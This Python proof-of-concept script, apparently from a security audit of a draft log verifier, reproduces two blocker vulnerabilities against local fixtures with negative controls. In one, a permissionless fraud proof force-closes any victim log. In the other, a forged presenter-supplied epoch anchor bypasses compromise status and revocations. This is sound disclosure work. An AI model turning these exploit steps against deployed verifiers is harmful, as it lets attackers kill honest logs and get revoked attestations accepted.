#!/usr/bin/env python3
"""
PoC 01 (BLOCKER B-01 & B-02):
  - B-01: Universal Permissionless Zero-Cost Kill-Switch for ANY 0x14 Log via
          Mode 4 `cp_next_raw_hex` without `cp_prev` (`seallink_verifier.py:9366, 9942-9953, 10017-10023`).
  - B-02: Presenter-Controlled `log_ctx["trusted_epoch_anchor"]` Total 0x14 Verification,
          `expected_log_id`, `LOG_COMPROMISED`, `0x0b(role="log_seal")`, & Revocation Bypass
          (`seallink_verifier.py:10072, 8901-8914, 8958-8973, 8988-9013`).

Exit 0 iff BOTH exploits AND negative controls reproduce against unmodified draft.19 (fe8cc226).
"""
from __future__ import annotations

import copy
import sys
from pathlib import Path

ROOT = Path(__file__).resolve().parents[2]
sys.path.insert(0, str(ROOT / "tools"))

import build_draft11_suite as bd11
import build_refusal_matrix as rm
import seallink_ref as sl
import seallink_verifier as sv

GENESIS_MAIN = "000000000062b72c5e2ceb45fbc8587e807c155b0da735e6483dfba2f0a9c770"


def _h32(label: str) -> str:
    return sl.sha256(label.encode("utf-8")).hex()


def attack_b01_permissionless_mode4_killswitch() -> None:
    """
    Any anonymous attacker holding ZERO victim keys spends 1 own dust UTXO in a confirmed
    Profile-W 0x14 tx committing SHA256(b"not-valid-json"), submits Mode 4 fraud naming
    ANY victim log_id without `cp_prev` -> verify_log_fraud ADMITS and permanently closes
    victim's honest log as LOG_COMPROMISED!
    """
    v = sv.Tier1Verifier(enforce_schemas=True, require_jsonschema=True)
    eco = bd11._build_log_ecosystem("b01-victim", role="notary", with_4_checkpoints=False)
    victim_lid = eco["log_id"]

    ch = copy.deepcopy(eco["chain_at_cp2"])
    # Negative control: victim's honest cp_2 admits cleanly on fresh journal
    j = sv.FencedJournal(_h32("b01-journal"), chain_scope=("main", GENESIS_MAIN))
    rm.normalize_chain_fixture(ch)
    r_ctrl = v.verify_log_checkpoint(eco["cp2_env"], eco["cp2_tx"], sv.ChainView(ch), journal=j)
    assert r_ctrl.verdict == "ADMIT", f"Control failed: {r_ctrl}"

    # Attacker creates 1 unrelated dust UTXO and spends it with 0x14 SHA256(b"not-valid-json")
    att_kp = rm._kp("b01-anonymous-attacker")
    att_pol = {"kind": "key", "pk": att_kp["comp"]}
    att_spk = rm._spk_hex(att_pol)
    att_fund_tx = _h32("b01-att-fund")
    att_gen_tx = _h32("b01-att-gen")
    att_bad_tx = _h32("b01-att-bad-0x14")
    bad_raw = b"not-valid-json"
    bad_hash = sl.sha256(bad_raw).hex()
    opret_bad = sl.encode_opreturn(0x14, bad_hash).hex()

    ch["txs"][att_fund_tx] = {
        "confirmed_height": 749000,
        "inputs": [],
        "outputs": {"0": {"script_pubkey_hex": att_spk, "spent_by_txid": att_gen_tx, "value_sat": 5000}},
    }
    ch["txs"][att_gen_tx] = {
        "confirmed_height": 749005,
        "inputs": [rm.make_policy_input(att_fund_tx, 0, att_pol)],
        "outputs": {"0": {"script_pubkey_hex": att_spk, "spent_by_txid": att_bad_tx, "value_sat": 1000}},
    }
    ch["txs"][att_bad_tx] = {
        "confirmed_height": 749010,
        "inputs": [rm.make_policy_input(att_gen_tx, 0, att_pol)],
        "opreturn_hex": opret_bad,
        "outputs": {"0": {"script_pubkey_hex": opret_bad, "value_sat": 0}},
    }
    rm.normalize_chain_fixture(ch)
    chv = sv.ChainView(ch)

    # Control 2: malformed JSON on an UNCONFIRMED tx is refused
    ch_unconf = copy.deepcopy(ch)
    ch_unconf["txs"][att_bad_tx].pop("confirmed_height", None)
    ch_unconf["txs"][att_bad_tx].pop("block_hash", None)
    fraud_obj = {
        "cp_next_raw_hex": bad_raw.hex(),
        "cp_next_txid": att_bad_tx,
        "fraud_mode": "invalid_checkpoint_chain",
        "genesis": GENESIS_MAIN,
        "genesis_seal_outpoint": {"txid": att_gen_tx, "vout": 0},
        "log_id": victim_lid,
        "network": "main",
        "role": "notary",
        "type": "seallink-log-fraud/1",
    }
    r_unconf = v.verify_log_fraud(fraud_obj, sv.ChainView(ch_unconf), journal=sv.FencedJournal(_h32("b01-ju"), chain_scope=("main", GENESIS_MAIN)))
    assert r_unconf.verdict == "REFUSE"

    # EXPLOIT: Anonymous attacker submits Mode 4 fraud naming VICTIM'S log_id with attacker's own UTXO!
    r_kill = v.verify_log_fraud(fraud_obj, chv, journal=j)
    # Victim's honest cp_2 is now PERMANENTLY CLOSED as LOG_COMPROMISED!
    r_victim_after = v.verify_log_checkpoint(eco["cp2_env"], eco["cp2_tx"], chv, journal=j)

    print("[B-01 - Universal Permissionless Mode 4 cp_next_raw_hex Kill-Switch]")
    print(f"  Control (honest victim cp_2 before attack):   {r_ctrl.verdict}")
    print(f"  Control (unconfirmed attacker tx):            {r_unconf.verdict}/{r_unconf.refusal_code}")
    print(f"  EXPLOIT verify_log_fraud(victim_log_id):      {r_kill.verdict} (closures={len(j.closures)})")
    print(f"  Victim honest cp_2 AFTER permissionless kill: {r_victim_after.verdict}/{r_victim_after.refusal_code}")

    assert r_kill.verdict == "ADMIT"
    assert len(j.closures) == 1
    assert r_victim_after.verdict == "REFUSE" and r_victim_after.refusal_code == "LOG_COMPROMISED"


def attack_b02_presenter_forged_trusted_epoch_anchor() -> None:
    """
    `_verify_log_tracked_item:10072` falls back to untrusted `log_ctx.get("trusted_epoch_anchor")`.
    Even when victim log L_0 is CLOSED as LOG_COMPROMISED in journal and expected_log_id=L_0 is pinned,
    a presenter injects a forged `trusted_epoch_anchor` inside `log_ctx` for a fake successor L_fake
    with `predecessor_log_id=L_0` and `predecessor_terminal_denials_root=SMT_EMPTY_ROOT` ->
    skips `_authenticate_predecessor_chain`, skips `_verify_0x14_utxo_chain`, bypasses LOG_COMPROMISED,
    bypasses expected_log_id=L_0, erases ALL L_0 revocations, and ADMITS a revoked/forged notary act!
    """
    v = sv.Tier1Verifier(enforce_schemas=True, require_jsonschema=True)
    eco = bd11._build_log_ecosystem("b02-anchor", role="notary", with_4_checkpoints=False)
    victim_lid = eco["log_id"]
    iss_pin = eco["iss_role_pin"]
    iss_sk = eco["iss_role"]["sk"]

    ch = copy.deepcopy(eco["chain_at_cp2"])
    # Permanently close victim L_0 as LOG_COMPROMISED in verifier's journal!
    j = sv.FencedJournal(_h32("b02-journal"), chain_scope=("main", GENESIS_MAIN))
    j.record_closure(
        {"log_id": victim_lid, "role": "notary", "subject_kind": "log"},
        "LOG_COMPROMISED",
        observed_at=ch["now"],
        observed_height=ch["tip_height"],
    )

    # Negative control: presenting act on victim L_0 without forged anchor is refused LOG_COMPROMISED!
    rm.normalize_chain_fixture(ch)
    ctrl_ctx = {
        "batch_proof": eco["b1_proof"],
        "checkpoint": eco["cp1_env"],
        "checkpoint_txid": eco["cp1_tx"],
        "checkpoints_proof": eco["cp1_in_cp2_proof"],
        "head_checkpoint": eco["cp2_env"],
        "head_checkpoint_txid": eco["cp2_tx"],
        "smt_proof": sl.smt_prove({}, eco["denial_key"]),
    }
    r_ctrl = v.verify_notary_act(
        eco["item_env"], None, sv.ChainView(ch), journal=j, expected_log_id=victim_lid, log_ctx=ctrl_ctx
    )
    assert r_ctrl.verdict == "REFUSE" and r_ctrl.refusal_code == "LOG_COMPROMISED"

    # Build a completely unlinked fake epoch L_fake with NO log_seal key and NO handover from L_0!
    # Put the revoked item (eco["item_env"]) into L_fake's seq=2 checkpoint with EMPTY denials_root!
    fake_gen_op = {"txid": _h32("b02-nonexistent-genesis"), "vout": 0}
    fake_lid = sl.compute_log_id(
        "main", GENESIS_MAIN, "notary", iss_pin["name"], iss_pin["registration"],
        fake_gen_op, predecessor_log_id=victim_lid, predecessor_terminal_denials_root=sl.SMT_EMPTY_ROOT,
    )
    # Re-issue notary act pointing at fake_lid (only needs link.notary hot key; zero log_seal key!)
    act_p = copy.deepcopy(eco["item_env"]["payload"])
    act_p["log_id"] = fake_lid
    act_fake = sl.sign_envelope(act_p, [iss_sk])
    act_fake_id = sl.object_id(act_p)
    leaf_fake = sl.log_entry_digest(0x01, sl.content_addr(act_fake))
    _rt, _pfs = sl.build_merkle_tree([leaf_fake])
    bp_fake = _pfs[leaf_fake]
    dk_fake = f"act:{act_fake_id}|*"

    rand_kp = rm._kp("b02-random-utxo")
    rand_pol = {"kind": "key", "pk": rand_kp["comp"]}
    rand_spk = rm._spk_hex(rand_pol)
    rand_fund = _h32("b02-rand-fund")
    rand_prev = _h32("b02-rand-prev")
    cp_fake_tx = _h32("b02-cp-fake-tx")

    cp_fake_p = {
        "batch_count": 1,
        "batch_root": bp_fake["root"],
        "checkpoints_root": _h32("b02-any-root"),
        "cumulative_entries_count": 1,
        "denials_root": sl.SMT_EMPTY_ROOT,
        "genesis": GENESIS_MAIN,
        "genesis_seal_outpoint": fake_gen_op,
        "issuer": iss_pin,
        "log_id": fake_lid,
        "network": "main",
        "next_log_policy": rand_pol,
        "next_log_vout": 1,
        "predecessor_log_id": victim_lid,
        "prev_checkpoint_id": _h32("b02-fake-prev-cp"),
        "prev_log_outpoint": {"txid": rand_prev, "vout": 1},
        "role": "notary",
        "seq": 2,
        "terminal": False,
        "type": "seallink-log-checkpoint/1",
    }
    cp_fake_env = sl.sign_envelope(cp_fake_p, [iss_sk])
    cp_fake_sid = sl.checkpoint_state_id(cp_fake_p)
    opret_fake = sl.encode_opreturn(0x14, sl.content_addr(cp_fake_env)).hex()

    ch["txs"][rand_fund] = {
        "confirmed_height": 749000,
        "inputs": [],
        "outputs": {"0": {"script_pubkey_hex": rand_spk, "spent_by_txid": rand_prev, "value_sat": 5000}},
    }
    ch["txs"][rand_prev] = {
        "confirmed_height": 749010,
        "inputs": [rm.make_policy_input(rand_fund, 0, rand_pol)],
        "outputs": {"1": {"script_pubkey_hex": rand_spk, "spent_by_txid": cp_fake_tx, "value_sat": 2000}},
    }
    ch["txs"][cp_fake_tx] = {
        "confirmed_height": 749020,
        "inputs": [rm.make_policy_input(rand_prev, 1, rand_pol)],
        "opreturn_hex": opret_fake,
        "outputs": {
            "0": {"script_pubkey_hex": opret_fake, "value_sat": 0},
            "1": {"script_pubkey_hex": rand_spk, "value_sat": 1000},
        },
    }
    rm.normalize_chain_fixture(ch)
    chv = sv.ChainView(ch)

    forged_anchor = {
        "checkpoint_state_id": cp_fake_sid,
        "checkpoint_txid": cp_fake_tx,
        "denials_root": sl.SMT_EMPTY_ROOT,
        "genesis_seal_outpoint": fake_gen_op,
        "issuer_name": iss_pin["name"],
        "issuer_registration": iss_pin["registration"],
        "log_id": fake_lid,
        "predecessor_log_id": victim_lid,
        "predecessor_terminal_denials_root": sl.SMT_EMPTY_ROOT,
    }
    exploit_ctx = {
        "batch_proof": bp_fake,
        "checkpoint": cp_fake_env,
        "checkpoint_txid": cp_fake_tx,
        "head_checkpoint": cp_fake_env,
        "head_checkpoint_txid": cp_fake_tx,
        "smt_proof": sl.smt_prove({}, dk_fake),
        "trusted_epoch_anchor": forged_anchor,  # Presenter-controlled!
    }
    r_exp = v.verify_notary_act(
        act_fake, None, chv, journal=j, expected_log_id=victim_lid, log_ctx=exploit_ctx
    )
    poisoned_root = j.log_heads.get(fake_lid, {}).get("root_log_id")

    print("[B-02 - Presenter-Controlled log_ctx['trusted_epoch_anchor'] Total 0x14 Bypass]")
    print(f"  Control (closed L_0 without forged anchor): {r_ctrl.verdict}/{r_ctrl.refusal_code}")
    print(f"  EXPLOIT (forged anchor in log_ctx):         {r_exp.verdict} (expected_log_id=L_0 BYPASSED!)")
    print(f"  Poisoned journal root_log_id == victim L_0: {poisoned_root == victim_lid}")

    assert r_exp.verdict == "ADMIT"
    assert poisoned_root == victim_lid


if __name__ == "__main__":
    attack_b01_permissionless_mode4_killswitch()
    attack_b02_presenter_forged_trusted_epoch_anchor()
    print("POC_01_REPRODUCED_OK")
